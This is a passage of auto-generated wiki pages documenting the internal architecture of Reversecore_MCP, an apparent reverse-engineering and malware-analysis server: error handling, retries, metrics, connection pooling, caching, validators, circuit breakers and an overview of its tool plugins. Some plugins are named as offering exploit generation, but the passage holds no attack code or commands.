        T3 --> T4["Record start_time and Correlation ID"]
        T4 --> T5["Execute target function (Sync/Async)"]
        T5 -- "Success" --> T6["Calculate execution_time_ms"]
        T5 -- "Exception" --> T7["Log error with exc_info=True"]
        T6 --> T8["Inject metadata into ToolResult"]
        T7 --> T9["Re-raise Exception for handle_tool_errors"]
    end
    subgraph "Code Entity Space"
        T2 --- E1["[reversecore_mcp/core/decorators.py:26-168]()"]
        T3 --- E2["[reversecore_mcp/core/decorators.py:60-72]()"]
        T5 --- E3["[reversecore_mcp/core/decorators.py:83-83]()"]
        T7 --- E4["[reversecore_mcp/core/decorators.py:96-107]()"]
    end
```

Sources: `[reversecore_mcp/core/decorators.py:26-168]()`

---

## 3. Centralized Exception Mapping to ToolResult Error Codes

To decouple core domain errors from MCP wire representations, `reversecore_mcp/core/error_handling.py` provides `_handle_exception()`, which maps Python exceptions to standardized `ToolResult` failure objects containing error codes, user-facing hints, recovery instructions, and debug payloads `[reversecore_mcp/core/error_handling.py:27-137]()`.

| Exception Class | ToolResult Error Code | Retryable | Recovery Hint / Description |
| :--- | :--- | :--- | :--- |
| `ToolNotFoundError` | `TOOL_NOT_FOUND` | `False` | Required binary or CLI tool missing on PATH `[reversecore_mcp/core/error_handling.py:40-48]()`. |
| `ExecutionTimeoutError` | `TIMEOUT` | `True` | Subprocess or analysis operation exceeded timeout limit `[reversecore_mcp/core/error_handling.py:50-58]()`. |
| `OutputLimitExceededError` | `OUTPUT_LIMIT` | `False` | Output buffer overflow; use pagination or narrower filters `[reversecore_mcp/core/error_handling.py:60-71]()`. |
| `ValidationError` | `VALIDATION_ERROR` | `False` | Path traversal violation or outside workspace bounds `[reversecore_mcp/core/error_handling.py:73-81]()`. |
| `EmulationError` | `EMULATION_ERROR` | `False` | Qiling/ESIL emulation failure or architecture mismatch `[reversecore_mcp/core/error_handling.py:83-90]()`. |
| `SampleHashMismatchError` | `SAMPLE_HASH_MISMATCH` | `False` | Binary SHA-256 hash does not match bound case state `[reversecore_mcp/core/error_handling.py:92-105]()`. |
| `CaseNotFoundError` | `CASE_NOT_FOUND` | `False` | Specified investigation case ID does not exist `[reversecore_mcp/core/error_handling.py:107-115]()`. |
| `InvalidPhaseTransitionError` | `INVALID_PHASE_TRANSITION` | `False` | Sequential workflow phase violation (force override available) `[reversecore_mcp/core/error_handling.py:117-125]()`. |
| `Exception` (Generic) | `INTERNAL_ERROR` | `False` | Unexpected internal exception with exception type captured `[reversecore_mcp/core/error_handling.py:127-136]()`. |

Sources: `[reversecore_mcp/core/error_handling.py:27-137]()`

---

## 4. Retry and Backoff Mechanics

The `handle_tool_errors` decorator implements exponential backoff retry logic for transient failures (such as temporary subprocess locks or resource exhaustion) `[reversecore_mcp/core/error_handling.py:149-181]()`.

```python
# Conceptual retry calculation from error_handling.py
wait_time = backoff * (2 ** attempt)
```

If an exception occurs and `attempt < max_retries`, the wrapper logs a warning with the retry count and sleeps for `wait_time` before retrying `[reversecore_mcp/core/error_handling.py:179-185]()`. Non-retryable exceptions or exhaustion of retries invokes `_handle_exception()` to return a clean `ToolResult` failure `[reversecore_mcp/core/error_handling.py:27-137]()`.

Sources: `[reversecore_mcp/core/error_handling.py:149-228]()`

---

## 5. Performance Metrics Collection

The `MetricsCollector` class in `reversecore_mcp/core/metrics.py` tracks runtime performance metrics for tools, caches, and circuit breaker states in a thread-safe manner `[reversecore_mcp/core/metrics.py:18-39]()`.

### Bounded Memory Protection
To prevent unbounded memory growth during long-running daemon sessions, internal dictionaries enforce strict entry caps using FIFO eviction via `_evict_oldest()`:
- `MAX_TOOL_ENTRIES = 500` `[reversecore_mcp/core/metrics.py:29-29]()`
- `MAX_CACHE_ENTRIES = 200` `[reversecore_mcp/core/metrics.py:30-30]()`
- `MAX_CIRCUIT_BREAKER_ENTRIES = 100` `[reversecore_mcp/core/metrics.py:31-31]()`

The `track_metrics` decorator automatically measures tool execution duration, tracks call counts, tallies error frequencies, and monitors timeout rates `[reversecore_mcp/core/metrics.py:62-94, 170-193]()`.

Sources: `[reversecore_mcp/core/metrics.py:18-193]()`

---

## 6. Error Formatting Utilities

The `reversecore_mcp/core/error_formatting.py` module provides helper utilities to format exceptions into human-readable strings or structured JSON dictionaries based on configuration settings (`structured_errors`) `[reversecore_mcp/core/error_formatting.py:11-26]()`.

- `format_error()`: Inspects `ReversecoreError` attributes (`error_code`, `error_type`, `message`, `details`) or wraps generic exceptions into `RCMCP-E000` structured payloads `[reversecore_mcp/core/error_formatting.py:28-51]()`.
- `get_validation_hint()`: Analyzes validation exception strings to return actionable user remediation hints regarding workspace boundaries, missing files, or directory routing `[reversecore_mcp/core/error_formatting.py:74-93]()`.

Sources: `[reversecore_mcp/core/error_formatting.py:1-93]()`

---

# Page: Service Container, R2 Connection Pool, and Caching

# Service Container, R2 Connection Pool, and Caching

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [docs/api/tool-contract.md](docs/api/tool-contract.md)
- [reversecore_mcp/core/analysis_cache.py](reversecore_mcp/core/analysis_cache.py)
- [reversecore_mcp/core/audit.py](reversecore_mcp/core/audit.py)
- [reversecore_mcp/core/binary_cache.py](reversecore_mcp/core/binary_cache.py)
- [reversecore_mcp/core/container.py](reversecore_mcp/core/container.py)
- [reversecore_mcp/core/metrics.py](reversecore_mcp/core/metrics.py)
- [reversecore_mcp/core/r2_helpers.py](reversecore_mcp/core/r2_helpers.py)
- [reversecore_mcp/core/r2_pool.py](reversecore_mcp/core/r2_pool.py)
- [reversecore_mcp/core/resource_manager.py](reversecore_mcp/core/resource_manager.py)
- [reversecore_mcp/tools/analysis/cache_tools.py](reversecore_mcp/tools/analysis/cache_tools.py)
- [tests/unit/core/test_analysis_cache.py](tests/unit/core/test_analysis_cache.py)
- [tests/unit/core/test_config.py](tests/unit/core/test_config.py)
- [tests/unit/core/test_container.py](tests/unit/core/test_container.py)
- [tests/unit/core/test_execution.py](tests/unit/core/test_execution.py)
- [tests/unit/core/test_json_utils.py](tests/unit/core/test_json_utils.py)
- [tests/unit/core/test_loader.py](tests/unit/core/test_loader.py)
- [tests/unit/core/test_metrics.py](tests/unit/core/test_metrics.py)
- [tests/unit/core/test_plugin.py](tests/unit/core/test_plugin.py)
- [tests/unit/core/test_r2_helpers.py](tests/unit/core/test_r2_helpers.py)
- [tests/unit/core/test_r2_pool.py](tests/unit/core/test_r2_pool.py)
- [tests/unit/core/test_resilience.py](tests/unit/core/test_resilience.py)
- [tests/unit/core/test_resource_manager.py](tests/unit/core/test_resource_manager.py)
- [tests/unit/tools/analysis/test_cache_tools.py](tests/unit/tools/analysis/test_cache_tools.py)
- [tests/unit/tools/radare2/test_r2_db.py](tests/unit/tools/radare2/test_r2_db.py)
- [tests/unit/tools/test_result_cache.py](tests/unit/tools/test_result_cache.py)

</details>



## Purpose and Scope
This page details the core infrastructure subsystems responsible for dependency injection, Radare2 process pooling, adaptive execution tuning, session lifecycle management, and high-performance caching in `Reversecore_MCP`. It covers the implementation mechanics of `ServiceContainer`, `R2ConnectionPool`, adaptive analysis sizing, dynamic timeout calculators, and the multi-tier caching subsystems (`analysis_cache`, `binary_cache`, and SQLite/Redis fallbacks).

---

## 1. ServiceContainer Dependency Injection Architecture

The `ServiceContainer` class in `reversecore_mcp/core/container.py` provides a lightweight, thread-safe dependency injection mechanism for managing system services, singletons, and factories.

### Key Capabilities
- **Singleton Management**: Instances are created lazily or eagerly via factories and reused across requests [reversecore_mcp/core/container.py:40-117]().
- **Factory Support**: Registers factories that instantiate fresh objects per retrieval [reversecore_mcp/core/container.py:80-90]().
- **Test Overrides**: Allows substituting services with mocks via `override()` and clearing them with `reset_overrides()` [reversecore_mcp/core/container.py:141-157]().
- **Async Lifecycle Hooks**: Coordinates asynchronous startup (`initialize_async`) and teardown (`shutdown_async`) for managed services [reversecore_mcp/core/container.py:196-208]().

```mermaid
title "ServiceContainer Architecture and Data Flow"
graph TD
    SC["ServiceContainer<br/>(reversecore_mcp/core/container.py)"] -->|Manages| S["Singletons<br/>(_singletons)"]
    SC -->|Manages| SF["Singleton Factories<br/>(_singleton_factories)"]
    SC -->|Manages| F["Factories<br/>(_factories)"]
    SC -->|Overrides for Tests| O["Overrides<br/>(_overrides)"]
    
    Client["Caller / Tool Plugin"] -->|Calls get(name)| SC
    SC -->|Check override| O
    SC -->|Check instantiated| S
    SC -->|Instantiate & Cache| SF
    SC -->|Create new instance| F
```
*Sources: `reversecore_mcp/core/container.py:40-208`*

---

## 2. R2ConnectionPool and LRU Eviction

Radare2 operations are performance-intensive when spawning a new process per command. The `R2ConnectionPool` class in `reversecore_mcp/core/r2_pool.py` manages persistent `r2pipe` connections with bounded concurrency and LRU eviction.

### Implementation Mechanics
- **Bounded Pool Size**: Configured via `REVERSECORE_R2_POOL_SIZE` (default: 3) or constructor arguments [reversecore_mcp/core/r2_pool.py:41-64]().
- **LRU Eviction**: Utilizes `collections.OrderedDict` to track connection access order and evict the oldest idle connection when capacity is reached [reversecore_mcp/core/r2_pool.py:80-164]().
- **Health Checking**: Validates connection responsiveness periodically (`_is_connection_healthy`) to discard dead or hanging pipes [reversecore_mcp/core/r2_pool.py:122-150]().
- **Thread & Async Safety**: Employs `threading.RLock`, `asyncio.Lock`, and semaphores to coordinate access across concurrent worker threads and event loops [reversecore_mcp/core/r2_pool.py:81-94]().

```mermaid
title "R2ConnectionPool LRU Eviction and Acquisition Flow"
graph TD
    Req["Acquire Connection<br/>(r2_pool.py)"] --> CheckPool{"Pool Full?"}
    CheckPool -->|No| CreateR2["Spawn r2pipe Process<br/>(_stats['connections_created'])"]
    CheckPool -->|Yes| Evict["Evict Oldest LRU Item<br/>(_evict_oldest_connection)"]
    Evict --> CreateR2
    CreateR2 --> Health{"Health Check Valid?"}
    Health -->|No| Reconnect["Reconnect / Re-spawn<br/>(_stats['reconnections'])"]
    Health -->|Yes| ReturnConn["Return Active r2pipe Instance"]
```
*Sources: `reversecore_mcp/core/r2_pool.py:41-189`*

---

## 3. Adaptive Analysis Levels and Dynamic Timeouts

To prevent long-running analysis freezes on massive binaries while ensuring deep analysis on smaller samples, `reversecore_mcp/core/r2_helpers.py` provides adaptive sizing and timeout scaling.

### Thresholds and Strategies
- **File Size Bins**:
  - Small files (`< 10 MB`): Uses full analysis (`aaa`) [reversecore_mcp/core/r2_helpers.py:30-34, 159-163]().
  - Medium files (`10 MB - 50 MB`): Uses basic analysis (`aa`) [reversecore_mcp/core/r2_helpers.py:31-34, 163-166]().
  - Large files (`50 MB - 200 MB`): Uses minimal analysis (`aab`) [reversecore_mcp/core/r2_helpers.py:32-34, 167-172]().
  - Massive files (`> 200 MB`): Skips analysis (`-n`) to prevent resource exhaustion [reversecore_mcp/core/r2_helpers.py:33-34, 173-176]().
- **Dynamic Timeouts**: Calculates timeouts dynamically via `calculate_dynamic_timeout()` combining a base timeout with an additional scale factor per megabyte (`base_timeout + 2s/MB`) [reversecore_mcp/core/r2_helpers.py:108-135]().

```
Sources: `reversecore_mcp/core/r2_helpers.py:30-201`
```

---

## 4. Session Lifecycle Hooks and Background Resource Management

The `ResourceManager` class in `reversecore_mcp/core/resource_manager.py` handles periodic cleanup and process supervision.

### Responsibilities
- **Temporary File Cleanup**: Scans the workspace periodically for stale `.tmp`, `.r2_*`, and extraction directories (`binwalk_extract_*`) exceeding `file_retention_minutes` and unlinks them [reversecore_mcp/core/resource_manager.py:20-38, 119-183]().
- **Zombie Process Reaping**: Tracks subprocess PIDs spawned during tool execution and reaps zombie processes using `os.waitpid(pid, os.WNOHANG)` [reversecore_mcp/core/resource_manager.py:39-46, 91-118]().

```
Sources: `reversecore_mcp/core/resource_manager.py:20-183`
```

---

## 5. Caching Subsystems

`Reversecore_MCP` integrates multiple specialized caching layers to accelerate repetitive triage tasks.

### Subsystem Summary

| Cache Subsystem | Module Path | Primary Storage | Key Strategy | Purpose |
|---|---|---|---|---|
| **Analysis Cache** | `reversecore_mcp/core/analysis_cache.py` | Redis + SQLite WAL (`.reversecore_cache.db`) | SHA-256 binary hash + function address + decompiler name | Caches Ghidra and Radare2 decompilation outputs across runs [reversecore_mcp/core/analysis_cache.py:1-92]() |
| **Binary Metadata Cache** | `reversecore_mcp/core/binary_cache.py` | In-memory dictionary (`BinaryMetadataCache`) | Absolute file path + modification time (`st_mtime`) with TTL validation | Caches file metadata to reduce frequent filesystem `stat()` calls [reversecore_mcp/core/binary_cache.py:21-138]() |
| **Result Cache** | Tool plugin execution wrappers | Memory / Redis | Input arguments hash | Avoids re-running deterministic static analysis tools |
| **Evidence Cache** | Incident reconstruction engine | Workspace SQLite / JSON stores | Evidence entity ID / correlation hash | Stores intermediate forensic correlation entities |

### Analysis Cache SQLite Fallback & Provenance
When Redis is unavailable or unconfigured, `analysis_cache.py` automatically initializes a local SQLite database with Write-Ahead Logging (WAL) enabled [reversecore_mcp/core/analysis_cache.py:33-92](). Entries track explicit provenance (`local`, `external_rcpack`, or `legacy_unverified`) to verify data origin during portable cache imports [reversecore_mcp/core/analysis_cache.py:62-92]().

```
Sources: `reversecore_mcp/core/analysis_cache.py:1-189`, `reversecore_mcp/core/binary_cache.py:21-138`
```

---

# Page: Result Contracts, Validators, and JSON Utilities

# Result Contracts, Validators, and JSON Utilities

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.pre-commit-config.yaml](.pre-commit-config.yaml)
- [AGENTS.md](AGENTS.md)
- [reversecore_mcp/core/json_utils.py](reversecore_mcp/core/json_utils.py)
- [reversecore_mcp/core/resilience.py](reversecore_mcp/core/resilience.py)
- [reversecore_mcp/core/result.py](reversecore_mcp/core/result.py)
- [reversecore_mcp/core/validators.py](reversecore_mcp/core/validators.py)
- [reversecore_mcp/tools/analysis/static_analysis.py](reversecore_mcp/tools/analysis/static_analysis.py)
- [reversecore_mcp/tools/common/file_operations.py](reversecore_mcp/tools/common/file_operations.py)
- [reversecore_mcp/tools/malware/ioc_tools.py](reversecore_mcp/tools/malware/ioc_tools.py)
- [reversecore_mcp/tools/malware/rop_builder.py](reversecore_mcp/tools/malware/rop_builder.py)
- [reversecore_mcp/tools/radare2/__init__.py](reversecore_mcp/tools/radare2/__init__.py)
- [reversecore_mcp/tools/radare2/radare2_mcp_tools.py](reversecore_mcp/tools/radare2/radare2_mcp_tools.py)
- [tests/unit/core/test_resilience_extended.py](tests/unit/core/test_resilience_extended.py)
- [tests/unit/core/test_resources.py](tests/unit/core/test_resources.py)
- [tests/unit/core/test_validators_extended.py](tests/unit/core/test_validators_extended.py)
- [tests/unit/tools/common/test_cli_tools_mocked.py](tests/unit/tools/common/test_cli_tools_mocked.py)
- [tests/unit/tools/common/test_tools_edge_cases.py](tests/unit/tools/common/test_tools_edge_cases.py)
- [tests/unit/tools/malware/test_extract_iocs.py](tests/unit/tools/malware/test_extract_iocs.py)
- [tests/unit/tools/malware/test_rop_builder.py](tests/unit/tools/malware/test_rop_builder.py)
- [tests/unit/tools/test_backward_compat_shims.py](tests/unit/tools/test_backward_compat_shims.py)

</details>



This section covers the core infrastructure components responsible for standardizing tool execution outputs (`ToolResult`), validating incoming tool parameters (`validators.py`), accelerating serialization and parsing via `orjson` (`json_utils.py`), and protecting system stability via resilience patterns such as circuit breakers (`resilience.py`).

---

## 1. Result Contracts and Structured Outputs (`reversecore_mcp/core/result.py`)

The Reversecore MCP server standardizes all tool responses using rigid Pydantic models defined in `reversecore_mcp/core/result.py`. Every tool returns a `ToolResult`, which is a union type of either `ToolSuccess` or `ToolError` [reversecore_mcp/core/result.py:1-176]().

### Key Result Structures

- **`ToolSuccess`**: Represents successful execution, containing the primary payload (`data`), operational `warnings`, custom metadata (`meta` / `metadata`), `PaginationMeta`, `TruncationMeta`, and `recommended_next_tools` hints [reversecore_mcp/core/result.py:132-150]().
- **`ToolError`**: Represents a failed invocation, tracking an `error_code`, human-readable `message`, recovery `hint`, machine-readable `error` (`ErrorInfo`), and optional `details` [reversecore_mcp/core/result.py:152-174]().
- **`TruncationMeta` & `ContinuationInfo`**: Manages bounded outputs by recording captured vs. returned bytes, saved artifact paths, and continuation offsets for retrieval tools [reversecore_mcp/core/result.py:105-121]().

```mermaid
graph TD
    A["AI Agent Request"] --> B["Tool Execution function_name"]
    B --> C{"Execution Outcome"}
    C -- "Success" --> D["success() result.py:188"]
    C -- "Error / Exception" --> E["failure() result.py:228"]
    D --> F["ToolSuccess result.py:132"]
    E --> G["ToolError result.py:152"]
    F --> H["JSON Serialization json_utils.py:38"]
    G --> H
    H --> I["Structured ToolResult Response"]

    classDef default fill:#fff,stroke:#333,stroke-width:1px;
    classDef process fill:#fff,stroke:#333,stroke-width:1px;
    class A,I,H,B,C,D,E,F,G process;
```

**Sources:** `reversecore_mcp/core/result.py:1-257` [reversecore_mcp/core/result.py:1-256]()

---

## 2. Input Validators (`reversecore_mcp/core/validators.py`)

To prevent command injection, shell escape vulnerabilities, and malformed parameter payloads, `reversecore_mcp/core/validators.py` implements targeted parameter checks [reversecore_mcp/core/validators.py:1-42]().

### Address Validation and Tool Dispatching

- **`validate_address_format()`**: Pre-compiles regular expression patterns (`_ADDRESS_PATTERN` and `_HEX_PREFIX_PATTERN`) to ensure addresses contain only safe alphanumeric, dot, underscore, and C++ symbol characters before passing them to analysis tools [reversecore_mcp/core/validators.py:11-41]().
- **`validate_tool_parameters()`**: Acts as a dispatcher matching tool names (e.g., `run_strings`, `run_radare2`, `emulate_machine_code`, `generate_signature`) to specific validation helper functions [reversecore_mcp/core/validators.py:43-74]().

```mermaid
graph TD
    A["validate_tool_parameters validators.py:43"] --> B{"tool_name match"}
    B -- "run_strings" --> C["_validate_strings_params validators.py:75"]
    B -- "run_radare2" --> D["_validate_radare2_params validators.py:86"]
    B -- "emulate_machine_code" --> E["_validate_emulation_params validators.py:133"]
    C --> F{"Valid min_length & max_output?"}
    D --> G{"r2_command present & str?"}
    E --> H{"Instructions within max limit?"}
    F -- "Invalid" --> I["raise ValidationError validators.py:9"]
    G -- "Invalid" --> I
    H -- "Invalid" --> I

    classDef default fill:#fff,stroke:#333,stroke-width:1px;
    classDef process fill:#fff,stroke:#333,stroke-width:1px;
    class A,B,C,D,E,F,G,H,I process;
```

**Sources:** `reversecore_mcp/core/validators.py:1-252` [reversecore_mcp/core/validators.py:1-251]()

---

## 3. High-Performance JSON Utilities (`reversecore_mcp/core/json_utils.py`)

`reversecore_mcp/core/json_utils.py` provides a drop-in replacement for Python's standard `json` module, leveraging `orjson` when available to achieve 3-5x faster parsing and serialization performance on hot execution paths [reversecore_mcp/core/json_utils.py:1-129]().

### Implementation Mechanics

- **Fast Path (`orjson`)**: When `orjson` is installed, `loads()` decodes byte or string data directly and wraps `orjson.JSONDecodeError` into standard library compatible exceptions [reversecore_mcp/core/json_utils.py:19-37]().
- **Serialization Handling**: `dumps()` maps indentation requests to `orjson.OPT_INDENT_2` and falls back gracefully to standard `json.dumps()` if an object type cannot be natively serialized by `orjson` [reversecore_mcp/core/json_utils.py:38-78]().
- **Fallback Path**: If `orjson` import fails, it binds functions directly to `_stdlib_json.loads` and `_stdlib_json.dumps` [reversecore_mcp/core/json_utils.py:79-116]().

**Sources:** `reversecore_mcp/core/json_utils.py:1-130` [reversecore_mcp/core/json_utils.py:1-129]()

---

## 4. Resilience Module — Circuit Breakers and Retries (`reversecore_mcp/core/resilience.py`)

To prevent cascading failures when external subprocesses or analysis plugins (such as Radare2 sessions or Ghidra decompilers) become unstable, `reversecore_mcp/core/resilience.py` implements the Circuit Breaker pattern with thread-safe state synchronization [reversecore_mcp/core/resilience.py:1-290]().

### Circuit States and Transitions

- **`CLOSED`**: Normal operation. Failures are tracked; if failures exceed `failure_threshold` within the evaluation window, the circuit transitions to `OPEN` [reversecore_mcp/core/resilience.py:36-99]().
- **`OPEN`**: Requests are blocked immediately, raising a `ToolExecutionError` until `recovery_timeout` seconds elapse [reversecore_mcp/core/resilience.py:38-74]().
- **`HALF_OPEN`**: Allows a single test request through to check recovery. Success closes the circuit; failure re-opens it [reversecore_mcp/core/resilience.py:39-105]().

```mermaid
graph TD
    A["CLOSED resilience.py:37"] -- "Failures >= failure_threshold" --> B["OPEN resilience.py:38"]
    B -- "recovery_timeout elapsed" --> C["HALF_OPEN resilience.py:39"]
    C -- "record_success() resilience.py:79" --> A
    C -- "record_failure() resilience.py:89" --> B

    classDef default fill:#fff,stroke:#333,stroke-width:1px;
    classDef process fill:#fff,stroke:#333,stroke-width:1px;
    class A,B,C process;
```

- **Ignored Exceptions**: User-level validation errors (`ValidationError`, `SecurityViolationError`, `FileNotFoundError`, `ValueError`) do not trip circuit breakers because they represent client-side input errors rather than tool infrastructure crashes [reversecore_mcp/core/resilience.py:27-33]().

**Sources:** `reversecore_mcp/core/resilience.py:1-291` [reversecore_mcp/core/resilience.py:1-290]()

---

# Page: Tool Plugins — Analysis Capabilities

# Tool Plugins — Analysis Capabilities

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [artifacts/benchmarks/benchmark_report.md](artifacts/benchmarks/benchmark_report.md)
- [artifacts/benchmarks/benchmark_summary.json](artifacts/benchmarks/benchmark_summary.json)
- [reversecore_mcp/tools/__init__.py](reversecore_mcp/tools/__init__.py)
- [reversecore_mcp/tools/analysis/__init__.py](reversecore_mcp/tools/analysis/__init__.py)
- [reversecore_mcp/tools/malware/__init__.py](reversecore_mcp/tools/malware/__init__.py)
- [reversecore_mcp/web/auth.py](reversecore_mcp/web/auth.py)
- [reversecore_mcp/web/endpoints.py](reversecore_mcp/web/endpoints.py)
- [reversecore_mcp/web/middleware.py](reversecore_mcp/web/middleware.py)
- [tests/unit/core/test_auth_endpoints.py](tests/unit/core/test_auth_endpoints.py)
- [tests/unit/core/test_server_main.py](tests/unit/core/test_server_main.py)

</details>



The Reversecore MCP (Model Context Protocol) server is built upon a modular plugin architecture, allowing for flexible and extensible analysis capabilities. This page provides a high-level overview of the eight primary tool categories, each implemented as a `Plugin` subclass [reversecore_mcp/core/plugin.py](), that register their specialized tools with the FastMCP server. These categories span various domains of binary reverse engineering, malware analysis, vulnerability research, and digital forensics.

Each plugin is designed to encapsulate a set of related tools, ensuring that dependencies are managed efficiently and that the system can gracefully handle cases where optional dependencies are not installed [reversecore_mcp/tools/__init__.py:1-7](). This modularity allows for tailored deployments, where only the necessary toolsets are loaded based on the `REVERSECORE_PROFILE` setting.

## Plugin Architecture Overview

The `reversecore_mcp.tools` package serves as the entry point for all tool modules. It uses a lazy loading mechanism for individual tool modules, meaning that importing the top-level `reversecore_mcp.tools` does not immediately load every optional dependency [reversecore_mcp/tools/__init__.py:98-109](). Instead, modules are loaded on first access or during plugin registration.

Each tool category is represented by a `Plugin` subclass, such as `AnalysisToolsPlugin` [reversecore_mcp/tools/analysis/__init__.py:49-51]() or `MalwareToolsPlugin` [reversecore_mcp/tools/malware/__init__.py:18-20](). These plugins implement a `register` method that takes the `mcp_server` instance and uses `mcp_server.tool()` to register individual tool functions [reversecore_mcp/tools/analysis/__init__.py:128-164]().

```mermaid
graph TD
    subgraph "Reversecore MCP Server"
        A[FastMCP Server] --> B(PluginLoader);
        B --> C1(AnalysisToolsPlugin);
        B --> C2(Radare2ToolsPlugin);
        B --> C3(MalwareToolsPlugin);
        B --> C4(ForensicsToolsPlugin);
        B --> C5(CVEHunterToolsPlugin);
        B --> C6(DeobfuscationToolsPlugin);
        B --> C7(DynamicToolsPlugin);
        B --> C8(CommonToolsPlugin);
    end

    subgraph "AnalysisToolsPlugin"
        C1 --> T1_1(parse_binary_with_lief);
        C1 --> T1_2(run_capa);
        C1 --> T1_3(run_strings);
        C1 --> T1_4(run_binwalk);
        C1 --> T1_5(detect_packer);
        C1 --> T1_6(generate_yara_rule);
        C1 --> T1_7(vt_lookup);
    end

    subgraph "MalwareToolsPlugin"
        C3 --> T3_1(adaptive_vaccine);
        C3 --> T3_2(dormant_detector);
        C3 --> T3_3(vulnerability_hunter);
        C3 --> T3_4(extract_iocs);
        C3 --> T3_5(run_yara);
        C3 --> T3_6(generate_poc_exploit);
    end

    style A fill:#f9f,stroke:#333,stroke-width:2px
    style B fill:#bbf,stroke:#333,stroke-width:2px
    style C1 fill:#ccf,stroke:#333,stroke-width:2px
    style C2 fill:#ccf,stroke:#333,stroke-width:2px
    style C3 fill:#ccf,stroke:#333,stroke-width:2px
    style C4 fill:#ccf,stroke:#333,stroke-width:2px
    style C5 fill:#ccf,stroke:#333,stroke-width:2px
    style C6 fill:#ccf,stroke:#333,stroke-width:2px
    style C7 fill:#ccf,stroke:#333,stroke-width:2px
    style C8 fill:#ccf,stroke:#333,stroke-width:2px
```
Sources:
- [reversecore_mcp/tools/__init__.py:1-7]()
- [reversecore_mcp/tools/__init__.py:98-109]()
- [reversecore_mcp/tools/analysis/__init__.py:49-51]()
- [reversecore_mcp/tools/analysis/__init__.py:128-164]()
- [reversecore_mcp/tools/malware/__init__.py:18-20]()

## Analysis Tools

The `AnalysisToolsPlugin` provides a comprehensive suite of static analysis capabilities. This includes parsing various binary formats (PE, ELF, Mach-O) using LIEF, detecting capabilities with CAPA, extracting strings, analyzing firmware with Binwalk, identifying packers/compilers with Detect It Easy (DIE), and generating signatures. It also offers diffing tools for binary variant analysis and integration with VirusTotal for reputation lookups.

For details on specific tools like `parse_binary_with_lief`, `run_capa`, `run_strings`, `run_binwalk`, `detect_packer`, `generate_yara_rule`, and `vt_lookup`, see [Static Analysis Tools — LIEF, CAPA, Strings, Binwalk, DIE, and Signatures](#3.2).
Sources:
- [reversecore_mcp/tools/analysis/__init__.py:56-59]()
- [reversecore_mcp/tools/analysis/__init__.py:128-164]()

## Radare2 Integration

The `Radare2ToolsPlugin` integrates the powerful Radare2 reverse engineering framework. This plugin manages `R2Session` lifecycles, handles `r2pipe` process management, and exposes a variety of Radare2 functionalities. These include opening and closing files, performing analysis, running arbitrary commands, disassembling functions, and decompiling code using `r2ghidra`. It also supports the R2 ESIL simulator and uses `r2_db` for annotation storage.

For a deep dive into Radare2 sessions, analysis, and Ghidra decompilation, see [Radare2 Integration — Sessions, Analysis, and Ghidra Decompilation](#3.1).
Sources:
- [reversecore_mcp/tools/__init__.py:51]()

## Malware Analysis Tools

The `MalwareToolsPlugin` focuses on tools for threat detection, indicator of compromise (IOC) extraction, YARA scanning, and exploit generation. It includes advanced capabilities such as adaptive vaccine generation (YARA rule generation and binary patching), dormant detector for hidden logic bombs, a vulnerability hunter, and an autonomous hunter pipeline. Other tools cover packer fingerprinting, proof-of-concept (PoC) exploit generation, ROP chain building, heap exploit analysis, and anti-analysis detection.

For more information on these tools, including `adaptive_vaccine`, `dormant_detector`, `vulnerability_hunter`, `extract_iocs`, `run_yara`, `packer_fingerprint`, `generate_poc_exploit`, `build_rop_chain`, `analyze_heap_exploit`, and `detect_anti_analysis`, see [Malware Analysis Tools — Threat Detection, IOCs, YARA, and Exploit Generation](#3.3).
Sources:
- [reversecore_mcp/tools/malware/__init__.py:26-28]()
- [reversecore_mcp/tools/malware/__init__.py:45-55]()

## CVE Hunter

The CVE Hunter subsystem is dedicated to automated vulnerability discovery. It orchestrates a pipeline that includes harness synthesis, hybrid fuzzing (combining AFL++ and angr concolic execution), ASAN crash triaging with CVSS scoring, and PoC minimization using delta-debugging. The `hunt_cve_pipeline` unifies these steps, and the system integrates with a benchmark runner for evaluation.

The benchmark report [artifacts/benchmarks/benchmark_report.md]() and summary [artifacts/benchmarks/benchmark_summary.json]() provide insights into the effectiveness of the CVE discovery process, tracking metrics like True Positive Rate (TPR), Mean Time-to-Crash (MTTC), and PoC minimization.

For a detailed explanation of the automated vulnerability discovery pipeline, see [CVE Hunter — Automated Vulnerability Discovery Pipeline](#3.4).
Sources:
- [reversecore_mcp/tools/__init__.py:34]()
- [artifacts/benchmarks/benchmark_report.md]()
- [artifacts/benchmarks/benchmark_summary.json]()

## Forensics Tools

The `ForensicsToolsPlugin` provides capabilities for memory, network, disk, and artifact analysis. It leverages Volatility3 for memory forensics (e.g., process listing, injection detection, string extraction, module dumping), Scapy for PCAP analysis (connection tracking, stream reconstruction), and Sleuth Kit for disk forensics. The plugin also supports artifact correlation, IoC enrichment, and timeline generation for incident response.

For an in-depth look at memory, network, disk, and artifact analysis tools, see [Forensics Tools — Memory, Network, Disk, and Artifact Analysis](#3.5).
Sources:
- [reversecore_mcp/tools/__init__.py:40-43]()

## Deobfuscation, Dynamic Analysis, and Source Auditing

This category encompasses tools for deobfuscation, dynamic analysis, and source code auditing. The `DeobfuscationToolsPlugin` includes a string decryptor, dead code eliminator, API hash resolver, and a comprehensive deobfuscation pipeline. The `DynamicToolsPlugin` offers a sandbox tracer, memory dumper, network capture, seccomp profile generation, and API hooking capabilities. Additionally, the system provides a source auditor, patch explainer, emulation tools, and fuzzing campaign management.

For more details on these advanced analysis techniques, see [Deobfuscation, Dynamic Analysis, and Source Auditing](#3.6).
Sources:
- [reversecore_mcp/tools/__init__.py:36-37]()

## Common Tools

The `CommonToolsPlugin` provides essential utilities that support various analysis workflows. These include file operations (e.g., `run_file`, `copy_to_workspace`, `scan_workspace`), batch operations, transaction management, and case state tracking. It also facilitates analyst handoffs through bundles, manages an evidence-driven priority queue, and offers planning tools. Meta-tools like `analyze_binary`, `triage_incident`, and `investigate_vulnerability` streamline complex tasks. The plugin also includes an assembler and server monitoring capabilities.

For a comprehensive overview of workspace management, case state, handoffs, and planning tools, see [Common Tools — Workspace, Case State, Handoffs, and Planning](#3.7).
Sources:
- [reversecore_mcp/tools/__init__.py:28-32]()

```mermaid
graph TD
    subgraph "Reversecore MCP Tool Categories"
        A[Analysis Tools] --> A1(Static Analysis);
        A --> A2(Diffing);
        A --> A3(Signature Generation);
        A --> A4(VT Lookup);

        R[Radare2 Integration] --> R1(R2Session Management);
